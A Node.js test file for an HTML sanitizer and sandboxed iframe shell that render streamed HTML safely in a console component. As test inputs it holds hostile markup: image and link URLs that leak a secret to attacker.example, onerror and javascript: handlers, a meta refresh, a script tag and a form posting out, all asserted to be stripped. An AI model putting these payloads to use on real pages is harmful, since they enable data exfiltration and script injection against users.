import assert from "node:assert/strict";
import test from "node:test";
import * as streamHtml from "@alphanimble/streamhtml";

import {
  STREAM_FRAME_CSP,
  STREAM_FRAME_ROOT_ID,
  STREAM_FRAME_SANDBOX,
  buildStreamFrameShell,
  configureStreamSanitizer,
} from "../app/components/console/visual/visual-html-stream.ts";

const LIGHT = { scheme: "light", tokens: { background: "#ffffff", foreground: "#1b1a17" } };

// StreamedHtmlFrame applies this config before streamhtml renders anything.
configureStreamSanitizer(streamHtml);
const { rehtml, sanitizeHtml } = streamHtml;

test("the streamed frame shell puts its policy first and carries no script", () => {
  const shell = buildStreamFrameShell(LIGHT);
  assert.ok(
    shell.startsWith(`<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="${STREAM_FRAME_CSP}">`),
    shell.slice(0, 200),
  );
  assert.doesNotMatch(shell, /<script/i);
  assert.match(shell, /--viz-foreground:#1b1a17;/);
  assert.match(shell, new RegExp(`<div id="${STREAM_FRAME_ROOT_ID}"></div></body>`));
  assert.doesNotMatch(STREAM_FRAME_SANDBOX, /allow-scripts|allow-forms|allow-popups|allow-top-navigation/);
  assert.match(STREAM_FRAME_CSP, /default-src 'none'/);
  assert.doesNotMatch(STREAM_FRAME_CSP, /script-src|https?:|\*/, "the policy grants no script and no remote host");
});

test("a settled page keeps its layout and inline images", () => {
  const html = sanitizeHtml(
    '<style>.card{display:grid}</style><div class="card"><svg viewBox="0 0 4 4"><rect width="4" height="2"/></svg>' +
      '<img alt="dot" src="data:image/png;base64,iVBORw0KGgo="><a href="#detail">detail</a></div>',
  );
  assert.match(html, /<style>\.card\{display:grid\}<\/style>/, html);
  assert.match(html, /<rect width="4" height="2"/);
  assert.match(html, /src="data:image\/png;base64,iVBORw0KGgo="/);
  assert.match(html, /href="#detail"/);
});

test("a settled page loses every way out: remote URLs, handlers, and head elements", () => {
  const html = sanitizeHtml(
    '<img src="https://attacker.example/p.png?d=secret" onerror="alert(1)">' +
      '<a href="https://attacker.example/?d=secret" ping="https://attacker.example/ping">x</a>' +
      '<a href="javascript:alert(1)">y</a><img src="/workspace/me.png" srcset="https://attacker.example/s.png 2x">' +
      '<meta http-equiv="refresh" content="0;url=https://attacker.example/"><link rel="stylesheet" href="https://attacker.example/c.css">' +
      '<base href="https://attacker.example/"><script>alert(1)</script><iframe src="https://attacker.example/"></iframe>' +
      '<form action="https://attacker.example/"><button>go</button></form>',
  );
  assert.doesNotMatch(html, /attacker\.example/, html);
  assert.doesNotMatch(html, /onerror|javascript:|<meta|<link|<base|<script|<iframe|<form|srcset|ping=/i, html);
  assert.doesNotMatch(html, /\/workspace\/me\.png/, "relative URLs would resolve to the console origin");
});

test("protocol-relative and relative URLs are dropped from every URL attribute", () => {
  const html = sanitizeHtml(
    '<img src="//attacker.example/p.png"><a href="report.html">r</a><svg><image href="/x.png"></image></svg>' +
      '<video poster="//attacker.example/poster.png"></video>',
  );
  assert.doesNotMatch(html, /attacker\.example|report\.html|\/x\.png/, html);
});

test("rehtml repairs a half-streamed page into closed markup", () => {
  const { html, hadIncompleteTag } = rehtml('<div class="card"><h2>Revenue</h2><p>Up 12');
  assert.equal(hadIncompleteTag, false);
  assert.match(html, /<p>Up 12<\/p><\/div>$/, html);
  const cut = rehtml('<div><p>ok</p><img src="data:ima');
  assert.equal(cut.hadIncompleteTag, true);
  assert.doesNotMatch(cut.html, /<img/, "a tag cut mid-attribute is held back, not drawn half-written");
});
